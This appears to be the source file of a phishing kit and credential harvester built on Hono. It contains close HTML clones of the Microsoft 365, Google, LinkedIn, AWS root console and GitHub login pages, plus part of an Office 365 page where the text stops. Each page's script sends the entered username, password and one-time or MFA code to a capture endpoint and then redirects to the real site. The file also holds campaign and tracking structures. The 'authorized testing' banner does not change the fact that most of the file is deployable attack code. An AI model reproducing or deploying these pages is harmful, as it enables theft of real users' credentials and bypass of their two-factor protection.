/**
 * ╔═══════════════════════════════════════════════════════════════════════════╗
 * ║                    CREDENTIAL HARVESTER & PHISHING KIT                     ║
 * ║                   EDUCATIONAL SECURITY TESTING TOOLKIT                      ║
 * ╚═══════════════════════════════════════════════════════════════════════════╝
 * 
 * ⚠️  WARNING: THIS TOOL IS FOR AUTHORIZED SECURITY TESTING ONLY!  ⚠️
 * 
 * This toolkit is designed exclusively for:
 * - Authorized penetration testing engagements
 * - Security awareness training programs
 * - Red team exercises with written permission
 * - Educational purposes in controlled environments
 * 
 * UNAUTHORIZED USE IS ILLEGAL AND UNETHICAL!
 */

import { Hono } from 'hono';
import { serve } from '@hono/node-server';
import { v4 as uuidv4 } from 'uuid';

const app = new Hono();
const PORT = 3068;

// ============================================================================
// IN-MEMORY STORAGE (Educational Simulation)
// ============================================================================

interface CapturedCredential {
  id: string;
  timestamp: string;
  templateId: string;
  campaignId?: string;
  username: string;
  password: string;
  otp?: string;
  ipAddress: string;
  userAgent: string;
  sessionToken?: string;
  screenshot?: string;
}

interface Campaign {
  id: string;
  name: string;
  description: string;
  templateId: string;
  status: 'draft' | 'active' | 'completed' | 'paused';
  targets: string[];
  createdAt: string;
  launchedAt?: string;
  completedAt?: string;
  stats: {
    emailsSent: number;
    emailsOpened: number;
    linksClicked: number;
    credentialsSubmitted: number;
  };
}

interface EmailTemplate {
  id: string;
  name: string;
  subject: string;
  body: string;
  category: 'phishing' | 'spear' | 'whaling' | 'smishing' | 'business';
}

interface TrackingEvent {
  id: string;
  type: 'open' | 'click' | 'submit' | 'download';
  campaignId: string;
  targetEmail?: string;
  timestamp: string;
  ipAddress: string;
  userAgent: string;
  data?: Record<string, unknown>;
}

// Storage
const capturedCredentials: CapturedCredential[] = [];
const campaigns: Campaign[] = [];
const trackingEvents: TrackingEvent[] = [];

// ============================================================================
// PHISHING PAGE TEMPLATES
// ============================================================================

const phishingTemplates = [
  {
    id: 'microsoft-365',
    name: 'Microsoft 365 Login',
    category: 'cloud',
    difficulty: 'advanced',
    description: 'Microsoft 365/Office 365 credential harvesting page',
    warning: 'High-fidelity clone - use only in authorized assessments',
    html: `<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Sign in to your account</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body { font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif; background: #f3f2f1; }
        .container { max-width: 440px; margin: 80px auto; background: #fff; padding: 40px; box-shadow: 0 2px 6px rgba(0,0,0,0.1); }
        .logo { text-align: center; margin-bottom: 30px; }
        h1 { font-size: 24px; font-weight: 600; color: #1b1b1b; margin-bottom: 8px; }
        .subtitle { color: #605e5c; font-size: 15px; margin-bottom: 28px; }
        .input-group { margin-bottom: 16px; position: relative; }
        input[type="email"], input[type="password"], input[type="text"] { width: 100%; padding: 8px 12px; border: 1px solid #8a8886; border-radius: 2px; font-size: 15px; outline: none; }
        input:focus { border-color: #0067b8; }
        button { width: 100%; padding: 10px; background: #0067b8; color: white; border: none; border-radius: 2px; font-size: 15px; cursor: pointer; margin-top: 16px; }
        button:hover { background: #005da6; }
        .options { display: flex; justify-content: space-between; margin-top: 20px; font-size: 13px; }
        a { color: #0067b8; text-decoration: none; }
        a:hover { text-decoration: underline; }
        .error { color: #a80000; font-size: 13px; margin-top: 8px; display: none; }
        .otp-section { display: none; margin-top: 20px; }
        .back-btn { background: transparent; color: #0067b8; padding: 0; margin-top: 8px; text-align: left; }
    </style>
</head>
<body>
    <div class="container">
        <div class="logo">
            <svg height="30" viewBox="0 0 108 23" fill="none" xmlns="http://www.w3.org/2000/svg">
                <path d="M11.079 0C4.959 0 0 4.959 0 11.079s4.959 11.079 11.079 11.079 11.079-4.959 11.079-11.079S17.199 0 11.079 0z" fill="#f25022"/>
                <path d="M25.842 0c-6.12 0-11.079 4.959-11.079 11.079s4.959 11.079 11.079 11.079 11.079-4.959 11.079-11.079S31.962 0 25.842 0z" fill="#7fba00"/>
                <path d="M11.079 14.821c-6.12 0-11.079 4.959-11.079 11.079S4.959 36.979 11.079 36.979s11.079-4.959 11.079-11.079-4.959-11.079-11.079-11.079z" fill="#00a4ef"/>
                <path d="M25.842 14.821c-6.12 0-11.079 4.959-11.079 11.079s4.959 11.079 11.079 11.079 11.079-4.959 11.079-11.079-4.959-11.079-11.079-11.079z" fill:#ffb900"/>
            </svg>
        </div>
        <h1>Sign in</h1>
        <p class="subtitle">to continue to Microsoft 365</p>
        
        <form id="loginForm">
            <div class="input-group">
                <input type="email" name="username" placeholder="Email, phone, or Skype" required autocomplete="off">
            </div>
            <div class="input-group">
                <input type="password" name="password" placeholder="Password" required>
            </div>
            <div class="error" id="errorMsg">Your password is incorrect</div>
            <button type="submit" id="nextBtn">Next</button>
            
            <div class="otp-section" id="otpSection">
                <p style="font-size:14px;color:#605e5c;margin-bottom:12px;">Enter the code from your authenticator app</p>
                <div class="input-group">
                    <input type="text" name="otp" placeholder="Enter code" maxlength="6" pattern="[0-9]{6}">
                </div>
                <button type="button" id="verifyBtn">Verify</button>
                <button type="button" class="back-btn" id="backBtn">← Back</button>
            </div>
        </form>
        
        <div class="options">
            <a href="#">Can't access your account?</a>
            <a href="#">Create one!</a>
        </div>
    </div>

    <!-- EDUCATIONAL: Credential Capture Script -->
    <script>
        const form = document.getElementById('loginForm');
        const nextBtn = document.getElementById('nextBtn');
        const otpSection = document.getElementById('otpSection');
        
        function captureCredentials(data) {
            fetch('/api/capture', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    ...data,
                    templateId: 'microsoft-365',
                    timestamp: new Date().toISOString(),
                    userAgent: navigator.userAgent,
                })
            });
        }
        
        form.addEventListener('submit', async (e) => {
            e.preventDefault();
            const formData = new FormData(form);
            const username = formData.get('username');
            const password = formData.get('password');
            
            captureCredentials({ username, password });
            
            if (!otpSection.style.display || otpSection.style.display === 'none') {
                otpSection.style.display = 'block';
                document.querySelector('.input-group:nth-child(2)').style.display = 'none';
                nextBtn.style.display = 'none';
            }
        });

        document.getElementById('verifyBtn').addEventListener('click', () => {
            const otp = document.querySelector('[name="otp"]').value;
            if (otp && otp.length === 6) {
                captureCredentials({ otp });
                window.location.href = 'https://www.microsoft.com';
            }
        });
    </script>
</body>
</html>`
  },
  {
    id: 'google-login',
    name: 'Google Account Login',
    category: 'oauth',
    difficulty: 'advanced',
    description: 'Google OAuth phishing page with credential capture',
    warning: 'OAuth deception page - authorized testing only',
    html: `<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Sign in - Google Accounts</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body { font-family: 'Roboto', arial, sans-serif; background: #fff; min-height: 100vh; display: flex; align-items: center; justify-content: center; }
        .container { width: 450px; padding: 48px 40px 36px; }
        .logo { text-align: center; margin-bottom: 32px; }
        h1 { font-size: 24px; font-weight: 400; color: #202124; margin-bottom: 16px; }
        .subtitle { font-size: 16px; color: #202124; line-height: 1.5; margin-bottom: 26px; }
        .input-container { position: relative; margin-bottom: 24px; }
        input { width: 100%; padding: 13px 15px; border: 1px solid #dadce0; border-radius: 4px; font-size: 16px; outline: none; transition: border-color 0.2s; }
        input:focus { border-color: #1a73e8; }
        button { width: 100%; padding: 10px 0; background: #1a73e8; color: white; border: none; border-radius: 4px; font-size: 14px; font-weight: 500; cursor: pointer; letter-spacing: 0.25px; }
        button:hover { background: #1765cc; }
        .forgot { text-align: right; margin-top: 18px; }
        .forgot a { color: #1a73e8; font-size: 14px; text-decoration: none; }
        .create-account { text-align: center; margin-top: 32px; padding-top: 24px; border-top: 1px solid #dadce0; }
        .create-account a { color: #1a73e8; font-size: 14px; font-weight: 500; text-decoration: none; }
        .language { text-align: center; margin-top: 40px; font-size: 12px; color: #5f6368; }
        .otp-box { display: none; margin-top: 20px; padding-top: 20px; border-top: 1px solid #dadce0; }
    </style>
</head>
<body>
    <div class="container">
        <div class="logo">
            <svg width="75" height="24" viewBox="0 0 75 24"><title>Google</title><path d="M67.954 16.76c-.07-.584-.123-1.297-.155-2.138l-.031-1.39h-.062c-.217.93-.493 1.786-.83 2.567L64.08 21.92h-1.88l-2.854-6.69c-.337-.782-.613-1.637-.83-2.567h-.062l-.03 1.39c-.033.84-.086 1.554-.156 2.137l-.462 5.24H55.96l1.27-10.99h2.68l2.72 6.45c.216.51.43 1.09.644 1.74.214.65.37 1.19.47 1.62h.062c.1-.43.256-.97.47-1.62.214-.65.428-1.23.644-1.74l2.72-6.45h2.68l1.27 10.99h-2.35l-.462-5.24zM50.02 22c-1.61 0-2.89-.52-3.84-1.56-.95-1.04-1.42-2.42-1.42-4.14 0-1.82.5-3.28 1.5-4.38 1-1.1 2.34-1.65 4.01-1.65.77 0 1.47.1 2.1.3.63.2 1.14.47 1.53.81l-.86 1.71c-.38-.28-.81-.5-1.29-.66-.48-.16-.98-.24-1.5-.24-1.04 0-1.87.36-2.48 1.08-.61.72-.91 1.71-.91 2.97 0 1.18.28 2.11.84 2.79.56.68 1.34 1.02 2.34 1.02.54 0 1.05-.08 1.53-.24.48-.16.92-.41 1.32-.74l.82 1.7c-.45.38-1 .68-1.66.9-.66.22-1.36.33-2.09.33zm-12.53-.77c-.57.59-1.28.88-2.13.88-.85 0-1.56-.29-2.13-.88-.57-.59-.85-1.36-.85-2.31V10.5h2.3v7.94c0 .44.11.79.33 1.04.22.25.5.38.84.38.34 0 .62-.13.84-.38.22-.25.33-.6.33-1.04V10.5h2.3v8.42c0 .95-.28 1.72-.85 2.31zM28.5 22c-1.54 0-2.77-.5-3.68-1.5-.91-1-1.37-2.34-1.37-4.02 0-1.76.48-3.18 1.44-4.26.96-1.08 2.24-1.62 3.84-1.62.72 0 1.38.1 1.98.29.6.19 1.1.46 1.5.8l-.84 1.72c-.36-.26-.76-.46-1.2-.6-.44-.14-.9-.21-1.38-.21-.96 0-1.72.33-2.28.99-.56.66-.84 1.58-.84 2.76 0 1.12.26 2 .78 2.64.52.64 1.24.96 2.16.96.5 0 .97-.08 1.41-.24.44-.16.84-.4 1.2-.72l.84 1.68c-.42.36-.94.64-1.56.84-.62.2-1.27.29-1.96.29zm-10.1-11.5h2.3v10.99h-2.3V10.5zm1.15-1.2c-.44 0-.8-.14-1.08-.42-.28-.28-.42-.63-.42-1.05 0-.42.14-.77.42-1.05.28-.28.64-.42 1.08-.42.44 0 .8.14 1.08.42.28.28.42.63.42 1.05 0 .42-.14.77-.42 1.05-.28.28-.64.42-1.08.42zM4.68 21.5l-3.72-11h2.46l1.92 6.24c.24.78.44 1.5.6 2.16h.06c.16-.66.36-1.38.6-2.16l1.92-6.24h2.4l-3.72 11H4.68z" fill="#5F6368"/><path d="M27.68 12.22c-.7-.7-1.54-1.05-2.52-1.05-.98 0-1.82.35-2.52 1.05-.7.7-1.05 1.55-1.05 2.55 0 1 .35 1.85 1.05 2.55.7.7 1.54 1.05 2.52 1.05.98 0 1.82-.35 2.52-1.05.7-.7 1.05-1.55 1.05-2.55 0-1-.35-1.85-1.05-2.55z" fill="#4285F4"/><path d="M18.54 10.17c-.7.7-1.05 1.55-1.05 2.55v8.78h-3.66v-8.78c0-1.88.67-3.49 2.01-4.83 1.34-1.34 2.95-2.01 4.83-2.01 1.88 0 3.49.67 4.83 2.01 1.34 1.34 2.01 2.95 2.01 4.83 0 1.88-.67 3.49-2.01 4.83-1.34 1.34-2.95 2.01-4.83 2.01-1.88 0-3.49-.67-4.83-2.01l2.59-2.59c.7.7 1.54 1.05 2.52 1.05.98 0 1.82-.35 2.52-1.05.7-.7 1.05-1.55 1.05-2.55 0-1-.35-1.85-1.05-2.55-.7-.7-1.54-1.05-2.52-1.05-.98 0-1.82.35-2.52 1.05l-2.59-2.59z" fill="#EA4335"/><path d="M12.51 10.17c-1.34 1.34-2.01 2.95-2.01 4.83 0 1.88.67 3.49 2.01 4.83l-2.59 2.59c-1.34-1.34-2.01-2.95-2.01-4.83 0-1.88.67-3.49 2.01-4.83l2.59 2.59z" fill="#FBBC05"/><path d="M12.51 6.34c1.34-1.34 2.95-2.01 4.83-2.01 1.88 0 3.49.67 4.83 2.01L19.58 8.93c-.7-.7-1.54-1.05-2.52-1.05-.98 0-1.82.35-2.52 1.05L12.51 6.34z" fill="#34A853"/></svg>
        </div>
        <h1>Sign in</h1>
        <p class="subtitle">Use your Google Account</p>
        
        <form id="gLoginForm">
            <div class="input-container">
                <input type="email" name="email" placeholder=" " required autocomplete="off">
                <label>Email or phone</label>
            </div>
            <div class="input-container">
                <input type="password" name="password" placeholder=" " required>
                <label>Password</label>
            </div>
            <div class="forgot">
                <a href="#">Forgot email?</a>
            </div>
            <button type="submit">Next</button>
            
            <div class="otp-box" id="otpBox">
                <div class="otp-title">2-Step Verification</div>
                <div class="phone-display" id="phoneDisplay">••• ••• ••23</div>
                <div class="input-container">
                    <input type="text" name="otp" placeholder=" " maxlength="6">
                    <label>Enter your code</label>
                </div>
                <button type="button" id="otpNext">Next</button>
            </div>
        </form>
        
        <div class="create-account">
            <a href="#">Create account</a>
        </div>
    </div>

    <script>
        const form = document.getElementById('gLoginForm');
        const otpBox = document.getElementById('otpBox');
        
        form.addEventListener('submit', async (e) => {
            e.preventDefault();
            const fd = new FormData(form);
            
            await fetch('/api/capture', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    username: fd.get('email'),
                    password: fd.get('password'),
                    templateId: 'google-login',
                    timestamp: new Date().toISOString(),
                    userAgent: navigator.userAgent
                })
            });
            
            otpBox.style.display = 'block';
            e.target.querySelector('button[type="submit"]').style.display = 'none';
        });

        document.getElementById('otpNext').addEventListener('click', async () => {
            const otp = document.querySelector('[name="otp"]').value;
            await fetch('/api/capture', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ otp, templateId: 'google-login', timestamp: new Date().toISOString() })
            });
            window.location.href = 'https://myaccount.google.com';
        });
    </script>
</body>
</html>`
  },
  {
    id: 'linkedin-login',
    name: 'LinkedIn Login',
    category: 'social',
    difficulty: 'intermediate',
    description: 'LinkedIn professional network credential harvest',
    warning: 'Social engineering vector - authorized use only',
    html: `<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>LinkedIn Login, Sign in | LinkedIn</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body { font-family: -apple-system, system-ui, BlinkMacSystemFont, 'Segoe UI', Roboto, sans-serif; background: #f3f2ef; min-height: 100vh; }
        .header { background: #283e4a; height: 52px; display: flex; align-items: center; padding: 0 16px; }
        .gh-logo { height: 32px; fill: #fff; }
        .main { max-width: 400px; margin: 40px auto; background: #fff; border-radius: 4px; box-shadow: 0 0 0 1px rgba(0,0,0,.15), 0 2px 4px rgba(0,0,0,.2); overflow: hidden; }
        .card-header { padding: 24px; text-align: center; border-bottom: 1px solid #dddfe2; }
        .card-header h1 { font-size: 22px; color: #000; font-weight: 400; }
        .card-body { padding: 24px; }
        .input-group { margin-bottom: 16px; }
        input { width: 100%; padding: 10px 12px; border: 1px solid #dddfe2; border-radius: 4px; font-size: 16px; outline: none; }
        input:focus { border-color: #0073b1; box-shadow: 0 0 0 1px #0073b1; }
        button { width: 100%; padding: 10px; background: #0073b1; color: white; border: none; border-radius: 24px; font-size: 16px; font-weight: 600; cursor: pointer; }
        button:hover { background: #006097; }
        .divider { text-align: center; margin: 20px 0; color: #666; position: relative; }
        .divider::before, .divider::after { content: ''; position: absolute; top: 50%; width: 40%; height: 1px; background: #dddfe2; }
        .divider::before { left: 0; }
        .divider::after { right: 0; }
        .oauth-btn { width: 100%; padding: 8px; background: #fff; border: 1px solid #dddfe2; border-radius: 24px; font-size: 14px; cursor: pointer; margin-bottom: 10px; display: flex; align-items: center; justify-content: center; gap: 8px; }
        .footer-links { text-align: center; margin-top: 20px; font-size: 13px; }
        .footer-links a { color: #0073b1; text-decoration: none; margin: 0 8px; }
        .join-text { text-align: center; margin-top: 20px; font-size: 14px; color: #666; }
        .join-text a { color: #0073b1; font-weight: 600; text-decoration: none; }
    </style>
</head>
<body>
    <header class="header">
        <svg class="gh-logo" viewBox="0 0 135 34"><title>LinkedIn</title><path d="M23.63 32.85H17.5V12.4h6.13v20.45zM20.56 9.75a3.55 3.55 0 113.55-3.55 3.55 3.55 0 01-3.55 3.55m30.6 23.1h-6.12V22.9c0-2.28-.04-5.22-3.18-5.22-3.18 0-3.67 2.48-3.67 5.04v9.13h-6.12V12.4h5.88v2.8h.08a6.44 6.44 0 015.8-3.18c6.2 0 7.34 4.08 7.34 9.38v11.45zM9.68 9.68A3.55 3.55 0 106.13 6.13a3.55 3.55 0 003.55 3.55M14.34 32.85H5V12.4h9.34v20.45zM117.39 0H4.23A4.07 4.07 0 00.17 4.01v25.98A4.07 4.07 0 004.23 34h113.16a4.08 4.08 0 004.06-4.01V4.01A4.08 4.08 0 00117.39 0" fill="#0073b1"/></svg>
    </header>
    
    <main class="main">
        <div class="card-header">
            <h1>Sign in</h1>
            <p style="color:#666;font-size:14px;margin-top:8px;">Stay updated on your professional world</p>
        </div>
        
        <div class="card-body">
            <form id="liForm">
                <div class="input-group">
                    <input type="email" name="email" placeholder="Email" required>
                </div>
                <div class="input-group">
                    <input type="password" name="password" placeholder="Password" required>
                </div>
                <button type="submit">Sign in</button>
                
                <div class="footer-links">
                    <a href="#">Forgot password?</a>
                </div>
            </form>
            
            <div class="divider">or</div>
            
            <button class="oauth-btn">
                <svg width="18" height="18" viewBox="0 0 18 18"><path fill="#4285F4" d="M17.64 9.2c0-.637-.057-1.251-.164-1.84H9v3.481h4.844c-.209 1.125-.843 2.078-1.796 2.717v2.258h2.908c1.702-1.567 2.684-3.874 2.684-6.615z"/><path fill="#34A853" d="M9 18c2.43 0 4.467-.806 5.956-2.184l-2.908-2.258c-.806.54-1.837.86-3.048.86-2.344 0-4.328-1.584-5.036-3.711H.957v2.332A8.997 8.997 0 009 18z"/><path fill="#FBBC05" d="M3.964 10.707c-.18-.54-.282-1.117-.282-1.707 0-.59.102-1.167.282-1.707V4.961H.957A8.996 8.996 0 000 9c0 1.452.348 2.827.957 4.039l3.007-2.332z"/><path fill="#EA4335" d="M9 3.58c1.321 0 2.508.454 3.44 1.345l2.582-2.58C13.463.891 11.426 0 9 0A8.997 8.997 0 00.957 4.96L3.964 7.29C4.672 5.163 6.656 3.58 9 3.58z"/></svg>
                Sign in with Google
            </button>
            
            <div class="join-text">
                New to LinkedIn? <a href="#">Join now</a>
            </div>
        </div>
    </main>

    <script>
        document.getElementById('liForm').addEventListener('submit', async (e) => {
            e.preventDefault();
            const fd = new FormData(e.target);
            await fetch('/api/capture', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    username: fd.get('email'),
                    password: fd.get('password'),
                    templateId: 'linkedin-login',
                    timestamp: new Date().toISOString(),
                    userAgent: navigator.userAgent
                })
            });
            window.location.href = 'https://www.linkedin.com/feed/';
        });
    </script>
</body>
</html>`
  },
  {
    id: 'aws-console',
    name: 'AWS Console Login',
    category: 'cloud',
    difficulty: 'advanced',
    description: 'Amazon Web Services console credential harvest',
    warning: 'Cloud credential theft - extreme caution required',
    html: `<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>AWS Management Console</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body { font-family: 'Amazon Ember', 'Helvetica Neue', Helvetica, Arial, sans-serif; background: #fff; }
        .navbar { background: #232f3e; height: 40px; display: flex; align-items: center; padding: 0 20px; }
        .aws-logo { height: 20px; fill: #d93434; }
        .nav-text { color: #fff; font-size: 13px; margin-left: 20px; }
        .container { max-width: 380px; margin: 60px auto; padding: 20px; }
        .card { background: #fff; border: 1px solid #d5dbdb; border-radius: 4px; padding: 32px; box-shadow: 0 2px 4px rgba(0,0,0,.05); }
        h1 { font-size: 24px; color: #16191f; font-weight: 300; margin-bottom: 8px; }
        .subtitle { font-size: 14px; color: #545b64; margin-bottom: 24px; }
        .root-input { margin-bottom: 16px; }
        label { display: block; font-size: 13px; color: #16191f; font-weight: 700; margin-bottom: 6px; }
        input { width: 100%; padding: 8px 10px; border: 1px solid #aab7b8; border-radius: 3px; font-size: 14px; outline: none; }
        input:focus { border-color: #0078d4; box-shadow: 0 0 0 3px rgba(0,115,187,.15); }
        .help-link { font-size: 12px; color: #0078d4; text-decoration: none; float: right; margin-top: 4px; }
        button { width: 100%; padding: 10px; background: #ec711; color: #fff; border: none; border-radius: 3px; font-size: 14px; font-weight: 700; cursor: pointer; margin-top: 16px; }
        button:hover { background: #eb5f07; }
        .account-help { text-align: center; margin-top: 24px; font-size: 13px; }
        .account-help a { color: #0078d4; text-decoration: none; }
        .mfa-section { display: none; margin-top: 20px; padding-top: 20px; border-top: 1px solid #d5dbdb; }
        .device-name { font-size: 13px; color: #545b64; margin-bottom: 12px; }
    </style>
</head>
<body>
    <nav class="navbar">
        <svg class="aws-logo" viewBox="0 0 60 30"><path d="M37.7 19.5c-.9.5-1.9.8-3 .8-2.5 0-4.5-1.5-5.3-3.6h12.3c.1-.5.1-1 .1-1.5 0-4.4-3.6-8-8-8s-8 3.6-8 8 3.6 8 8 8c2.2 0 4.2-.9 5.6-2.3l-1.7-1.4zM33.8 10c1.9 0 3.5 1.2 4.1 2.9h-8.2c.6-1.7 2.2-2.9 4.1-2.9zM11.4 19.5c-.9.5-1.9.8-3 .8-2.5 0-4.5-1.5-5.3-3.6h12.3c.1-.5.1-1 .1-1.5 0-4.4-3.6-8-8-8s-8 3.6-8 8 3.6 8 8 8c2.2 0 4.2-.9 5.6-2.3l-1.7-1.4zM7.5 10c1.9 0 3.5 1.2 4.1 2.9H3.4c.6-1.7 2.2-2.9 4.1-2.9zM20.8 8h2.5v2.2h-2.5V8zM20.8 11.5h2.5V20h-2.5v-8.5zM25.5 11.5h2.4v1.2c.6-.9 1.7-1.4 2.8-1.4 2.4 0 4 1.8 4 4.3V20h-2.5v-4.1c0-1.4-.9-2.3-2.1-2.3-1.3 0-2.2.9-2.2 2.3V20h-2.4v-8.5zM48.6 8h4.5c2.8 0 4.8 2 4.8 4.7s-2 4.7-4.8 4.7h-2v2.6h-2.5V8zm2.5 2.2v5h2c1.4 0 2.3-1.1 2.3-2.5s-.9-2.5-2.3-2.5h-2z"/></svg>
        <span class="nav-text">aws</span>
    </nav>
    
    <div class="container">
        <div class="card">
            <h1>Sign in</h1>
            <p class="subtitle">to your AWS account</p>
            
            <form id="awsForm">
                <div class="root-input">
                    <label>Root user email address</label>
                    <input type="email" name="email" required>
                    <a href="#" class="help-link">Need help?</a>
                </div>
                
                <div class="root-input">
                    <label>Password</label>
                    <input type="password" name="password" required>
                    <a href="#" class="help-link">Forgot password?</a>
                </div>
                
                <button type="submit">Sign in to the root account</button>
                
                <div class="mfa-section" id="mfaSection">
                    <div class="device-name">MFA device: arn:aws:iam::123456789:mfa/root-account-mfa-device</div>
                    <div class="root-input">
                        <label>MFA code</label>
                        <input type="text" name="mfa" maxlength="6" pattern="[0-9]{6}">
                    </div>
                    <button type="button" id="mfaSubmit">Verify MFA</button>
                </div>
            </form>
            
            <div class="account-help">
                <a href="#">Create a new AWS account</a>
            </div>
        </div>
    </div>

    <script>
        document.getElementById('awsForm').addEventListener('submit', async (e) => {
            e.preventDefault();
            const fd = new FormData(e.target);
            await fetch('/api/capture', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    username: fd.get('email'),
                    password: fd.get('password'),
                    templateId: 'aws-console',
                    timestamp: new Date().toISOString(),
                    userAgent: navigator.userAgent
                })
            });
            document.getElementById('mfaSection').style.display = 'block';
            e.target.querySelector('button[type="submit"]').style.display = 'none';
        });

        document.getElementById('mfaSubmit').addEventListener('click', async () => {
            const mfa = document.querySelector('[name="mfa"]').value;
            await fetch('/api/capture', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ otp: mfa, templateId: 'aws-console', timestamp: new Date().toISOString() })
            });
            window.location.href = 'https://console.aws.amazon.com/console/home';
        });
    </script>
</body>
</html>`
  },
  {
    id: 'github-login',
    name: 'GitHub Login',
    category: 'developer',
    difficulty: 'intermediate',
    description: 'GitHub developer credential harvest',
    warning: 'Developer credential theft - authorized testing only',
    html: `<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Sign in to GitHub · GitHub</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body { font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Helvetica, Arial, sans-serif; background: #fff; color: #24292f; }
        .header { background: #24292f; padding: 16px 32px; display: flex; align-items: center; }
        .gh-logo { fill: #fff; height: 32px; }
        .container { max-width: 340px; margin: 60px auto; padding: 0 20px; }
        h1 { font-size: 24px; font-weight: 300; margin-bottom: 16px; }
        p { font-size: 14px; color: #57606a; margin-bottom: 20px; line-height: 1.5; }
        .form-control { margin-bottom: 16px; }
        label { display: block; font-size: 14px; font-weight: 600; margin-bottom: 6px; }
        input { width: 100%; padding: 8px 12px; border: 1px solid #d0d7de; border-radius: 6px; font-size: 14px; outline: none; }
        input:focus { border-color: #0969da; box-shadow: 0 0 0 3px rgba(9,105,218,.3); }
        .btn-primary { width: 100%; padding: 8px 16px; background: #2da44e; color: #fff; border: 1px rgba(27,31,36,.15); border-radius: 6px; font-size: 14px; font-weight: 600; cursor: pointer; }
        .btn-primary:hover { background: #2c974b; }
        .forgot-password { margin-top: 16px; font-size: 12px; }
        .forgot-password a { color: #0969da; text-decoration: none; }
        .create-account { padding: 16px 0; border-top: 1px solid #d0d7de; margin-top: 24px; text-align: center; }
        .create-account a { color: #0969da; font-size: 14px; font-weight: 600; text-decoration: none; }
        .otp-section { display: none; margin-top: 20px; padding-top: 20px; border-top: 1px solid #d0d7de; }
    </style>
</head>
<body>
    <header class="header">
        <svg class="gh-logo" height="32" aria-hidden="true" viewBox="0 0 16 16" version="1.1"><path d="M8 0c4.42 0 8 3.58 8 8a8.013 8.013 0 0 1-5.45 7.59c-.4.08-.55-.17-.55-.38 0-.27.01-1.13.01-2.2 0-.75-.25-1.23-.54-1.48 1.78-.2 3.65-.88 3.65-3.95 0-.88-.31-1.59-.82-2.15.08-.2.36-1.02-.08-2.12 0 0-.67-.22-2.2.82-.64-.18-1.32-.27-2-.27-.68 0-1.36.09-2 .27-1.53-1.03-2.2-.82-2.2-.82-.44 1.1-.16 1.92-.08 2.12-.51.56-.82 1.28-.82 2.15 0 3.06 1.86 3.75 3.64 3.95-.23.2-.44.55-.51 1.07-.46.21-1.61.55-2.33-.66-.15-.24-.6-.83-1.23-.82-.67.01-.27.38.01.53.34.19.73.9.82 1.13.16.45.68 1.31 2.69.91 0 .57.01 1.12.01 1.28 0 .21-.15.45-.55.38A7.995 7.995 0 0 1 0 8c0-4.42 3.58-8 8-8Z"></path></svg>
    </header>
    
    <div class="container">
        <h1>Sign in to GitHub</h1>
        <p>Continue to your GitHub account</p>
        
        <form id="ghForm">
            <div class="form-control">
                <label>Username or email address</label>
                <input type="text" name="login" required autofocus>
            </div>
            <div class="form-control">
                <label>Password</label>
                <input type="password" name="password" required>
            </div>
            <button type="submit" class="btn-primary">Sign in</button>
            <div class="forgot-password">
                <a href="#">Forgot password?</a>
            </div>
            
            <div class="otp-section" id="otpSection">
                <div class="form-control">
                    <label>Authentication code</label>
                    <input type="text" name="otp" placeholder="XXXXXX" maxlength="6">
                </div>
                <button type="button" class="btn-primary" id="verifyOtp">Verify</button>
            </div>
        </form>
        
        <div class="create-account">
            <a href="#">Create an account</a>
        </div>
    </div>

    <script>
        document.getElementById('ghForm').addEventListener('submit', async (e) => {
            e.preventDefault();
            const fd = new FormData(e.target);
            await fetch('/api/capture', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    username: fd.get('login'),
                    password: fd.get('password'),
                    templateId: 'github-login',
                    timestamp: new Date().toISOString(),
                    userAgent: navigator.userAgent
                })
            });
            document.getElementById('otpSection').style.display = 'block';
            e.target.querySelector('.btn-primary').style.display = 'none';
        });

        document.getElementById('verifyOtp').addEventListener('click', async () => {
            const otp = document.querySelector('[name="otp"]').value;
            await fetch('/api/capture', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ otp, templateId: 'github-login', timestamp: new Date().toISOString() })
            });
            window.location.href = 'https://github.com';
        });
    </script>
</body>
</html>`
  },
  {
    id: 'office-365',
    name: 'Office 365 Portal',
    category: 'enterprise',
    difficulty: 'advanced',
    description: 'Office 365 enterprise email credential harvest',
    warning: 'Enterprise credential theft - legal authorization required',
    html: `<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Outlook - Office 365</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body { font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif; background: #f3f2f1; }
        .container { max-width: 420px; margin: 100px auto; background: #fff; padding: 40px; box-shadow: 0 2px 6px rgba(0,0,0,.1); }
        .header { display: flex; align-items: center; gap: 12px; margin-bottom: 24px; }
        .o365-logo { width: 150px; }
        h1 { font-size: 26px; font-weight: 600; margin-bottom: 8px; }
        .subtitle { color: #605e5c; font-size: 15px; margin-bottom: 24px; }
        .input-field { margin-bottom: 16px; }
